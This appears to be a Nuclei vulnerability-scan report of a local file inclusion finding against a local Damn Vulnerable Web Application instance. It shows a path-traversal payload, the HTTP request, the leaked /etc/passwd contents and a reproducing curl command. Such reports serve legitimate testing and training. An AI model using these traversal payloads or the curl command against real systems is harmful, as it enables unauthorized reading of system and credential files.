### Local File Inclusion - Linux (linux-lfi-fuzz) found on 127.0.0.1

----
**Details**: **linux-lfi-fuzz** matched at 127.0.0.1

**Protocol**: HTTP

**Full URL**: http://127.0.0.1:4280/vulnerabilities/fi/?page=/../../../../etc/passwd

**Timestamp**: Thu Nov 26 18:58:27 +0100 CET 2026

**Template Information**

| Key | Value |
| --- | --- |
| Name | Local File Inclusion - Linux |
| Authors | dhiyaneshdk |
| Tags | lfi, dast, linux, vuln |
| Severity | high |

**Request**
```http
GET /vulnerabilities/fi/?page=/../../../../etc/passwd HTTP/1.1
Host: 127.0.0.1:4280
User-Agent: Mozilla/5.0 (Knoppix; Linux i686) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36
Cookie: ***
Accept-Encoding: gzip


```

**Response**
```http
HTTP/1.1 200 OK
Cache-Control: no-store, no-cache, must-revalidate
Content-Type: text/html; charset=UTF-8
Date: Thu, 26 Nov 2026 17:58:26 GMT
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Pragma: no-cache
Server: Apache/2.4.71 (Debian)
Vary: Accept-Encoding
X-Powered-By: PHP/8.6.0

root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
_apt:x:42:65534::/nonexistent:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
<br />
<b>Warning</b>:  Cannot modify header information - headers already sent by (output started at /etc/passwd:1) in <b>/var/www/html/dvwa/includes/dvwaPage.inc.php</b> on line <b>384</b><br />
<br />
<b>Warning</b>:  Cannot modify header information - headers already sent by (output started at /etc/passwd:1) in <b>/var/www/html/dvwa/includes/dvwaPage.inc.php</b> on line <b>385</b><br />
<br />
<b>Warning</b>:  Cannot modify header information - headers already sent by (output started at /etc/passwd:1) in <b>/var/www/html/dvwa/includes/dvwaPage.inc.php</b> on line <b>386</b><br />
<!DOCTYPE html>

<html lang="en-GB">

	<head>
		<meta http-equiv="Content-Type" content="text/html; charset=UTF-8" />

		<title>Vulnerability: File Inclusion :: Damn Vulnerable Web Application (DVWA)</title>

		<link rel="stylesheet" type="text/css" href="../../dvwa/css/main.css" />

		<link rel="icon" type="\\image/ico" href="../../favicon.ico" />

		<script type="text/javascript" src="../../dvwa/js/dvwaPage.js"></script>

	</head>

	<body class="home light">
		<div id="container">

			<div id="header">

				<img src="../../dvwa/images/logo.png" alt="Damn Vulnerable Web Application" />
                <a href="#" onclick="javascript:toggleTheme();" class="theme-icon" title="Toggle theme between light and dark.">
                    <img src="../../dvwa/images/theme-light-dark.png" alt="Damn Vulnerable Web Application" />
                </a>
			</div>

			<div id="main_menu">

				<div id="main_menu_padded">
				<ul class="menuBlocks"><li class=""><a href="../../.">Home</a></li>
<li class=""><a href="../../instructions.php">Instructions</a></li>
<li class=""><a href="../../setup.php">Setup / Reset DB</a></li>
</ul><ul class="menuBlocks"><li class=""><a href="../../vulnerabilities/brute/">Brute Force</a></li>
<li class=""><a href="../../vulnerabilities/exec/">Command Injection</a></li>
<li class=""><a href="../../vulnerabilities/csrf/">CSRF</a></li>
<li class="selected"><a href="../../vulnerabilities/fi/.?page=include.php">File Inclusion</a></li>
<li class=""><a href="../../vulnerabilities/upload/">File Upload</a></li>
<li class=""><a href="../../vulnerabilities/captcha/">Insecure CAPTCHA</a></li>
<li class=""><a href="../../vulnerabilities/sqli/">SQL Injection</a></li>
<li class=""><a href="../../vulnerabilities/sqli_blind/">SQL Injection (Blind)</a></li>
<li class=""><a href="../../vulnerabilities/weak_id/">Weak Session IDs</a></li>
<li class=""><a href="../../vulnerabilities/xss_d/">XSS (DOM)</a></li>
<li class=""><a href="../../vulnerabilities/xss_r/">XSS (Reflected)</a></li>
<li class=""><a href="../../vulnerabilities/xss_s/">XSS (Stored)</a></li>
<li class=""><a href="../../vulnerabilities/csp/">CSP Bypass</a></li>
<li class=""><a href="../../vulnerabilities/javascript/">JavaScript Attacks</a></li>
<li class=""><a href="../../vulnerabilities/authbypass/">Authorisation Bypass</a></li>
<li class=""><a href="../../vulnerabilities/open_redirect/">Open HTTP Redirect</a></li>
<li class=""><a href="../../vulnerabilities/cryptography/">Cryptography</a></li>
<li class=""><a href="../../vulnerabilities/api/">API</a></li>
</ul><ul class="menuBlocks"><li class=""><a href="../../security.php">DVWA Security</a></li>
<li class=""><a href="../../phpinfo.php">PHP Info</a></li>
<li class=""><a href="../../about.php">About</a></li>
</ul><ul class="menuBlocks"><li class=""><a href="../../logout.php">Logout</a></li>
</ul>
				</div>

			</div>

			<div id="main_body">

				
				<br /><br />
				

			</div>

			<div class="clear">
			</div>

			<div id="system_info">
				<input type="button" value="View Help" class="popup_button" id='help_button' data-help-url='../../vulnerabilities/view_help.php?id=fi&security=low&locale=en' )"> <input type="button" value="View Source" class="popup_button" id='source_button' data-source-url='../../vulnerabilities/view_source.php?id=fi&security=low' )"> <div align="left"><em>Use.... Truncated ....
```

References: 
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Directory%20Traversal/Intruder/directory_traversal.txt
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/File%20Inclusion

**CURL command**
```sh
curl -X 'GET' -d '' -H 'Cookie: ***' -H 'User-Agent: Mozilla/5.0 (Knoppix; Linux i686) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36' 'http://127.0.0.1:4280/vulnerabilities/fi/?page=/../../../../etc/passwd'
```

----

Generated by [Nuclei v3.11.1](https://github.com/projectdiscovery/nuclei)